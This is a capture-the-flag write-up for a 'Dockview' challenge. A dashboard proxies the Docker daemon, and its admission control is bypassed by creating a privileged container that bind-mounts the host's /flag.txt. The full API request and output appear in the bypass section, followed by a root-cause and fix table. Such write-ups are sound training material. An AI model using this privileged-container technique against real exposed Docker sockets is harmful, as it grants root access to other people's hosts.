# Dockview — Write-up

- **Flag:** BlackHatIndia{d0cker_s0cket_is_the_new_ssh_bb93c56e}
- **Category:** Cloud / Container (exposed Docker daemon → admission-control bypass via Privileged)
- **Target:** https://l-3b18e6da857b40d8-8080.cb917a97.tb7.in

## 1. Recon

Dockview is a container dashboard that proxies the host Docker daemon over an HTTP bridge:

~~~text
POST /daemon  {"method":"GET|POST|DELETE","path":"/v1.43/containers/json","body":{...}}
→ {"status": <http code>, "body": <engine response>}
~~~

It speaks Docker Engine API v1.43; create, start, wait, logs, and delete all work. The pod talks to /var/run/docker.sock, so the bridge is effectively unauthenticated access to the daemon.

The home page warns that admission control DEVSEC-77 restricts host paths an unprivileged container may bind. Container start is rejected with 403 when a mount is not permitted. The goal is to read host /flag.txt.

~~~text
GET /version
→ {"Version":"24.0.7","ApiVersion":"1.43","KernelVersion":"6.8.0-41-generic"}
~~~

The runtime is a minimal simulation: exec supports only cat, ls, and id; id reports uid=1000(ctf). Admission is enforced at start time, not create time.

## 2. Mapping the admission control

A bind of host root is accepted at create (201) but denied at start:

~~~text
POST /v1.43/containers/{id}/start
→ 403 "mount denied by cluster security policy: '/' is outside the unprivileged
      bind allowlist (/srv/dockview/scratch, /var/lib/dockview/cache); see DEVSEC-77"
~~~

Only two host paths may be bind-mounted by an unprivileged workload.

**Dead ends and why:**

- **Path traversal:** Binds with /srv/dockview/scratch/../../..:/host are canonicalized before checking, resolve to /, and are denied.
- **HostConfig.Mounts / local-volume device bind:** These bypassed the check (start returned 204 because the policy inspected Binds, not these), but the simulated runtime did not surface real content, so cat returned “No such file.” Passing the filter is not the same as reading the file.

## 3. The bypass — opt out of “unprivileged”

The policy is scoped to unprivileged containers, and the caller controls whether their container is privileged. Setting HostConfig.Privileged to true exempts the container from the bind allowlist, so a normal bind of the flag succeeds:

~~~http
POST /daemon
Content-Type: application/json

{"method":"POST","path":"/v1.43/containers/create","body":{
  "Image":"alpine",
  "Tty":true,
  "User":"0",
  "Cmd":["cat","/flag.txt"],
  "HostConfig":{"Privileged":true,"Binds":["/flag.txt:/flag.txt"]}
}}
~~~

The create response returns the container ID. POST to its /start and /wait endpoints, then read /logs:

~~~json
{"status":200,"body":"BlackHatIndia{d0cker_s0cket_is_the_new_ssh_bb93c56e}\n"}
~~~

## 4. Root cause and fix

| Weakness | Fix |
|---|---|
| The raw Docker daemon socket is proxied to untrusted callers. Access to docker.sock is root on the host. | Never expose the daemon socket, directly or through a bridge, to untrusted input. Put a constrained, allowlisted API in front of it. |
| Admission control exempts Privileged containers, but the caller chooses Privileged. | Deny Privileged, CapAdd, Devices, and all host-path mounts regardless of privilege level; evaluate the effective config, not a trusted subset. |
| The filter inspected only Binds, letting Mounts and volume-device options slip past. | Normalize every mount source across Binds, Mounts, and volume-driver options to one canonical path and validate them all. |
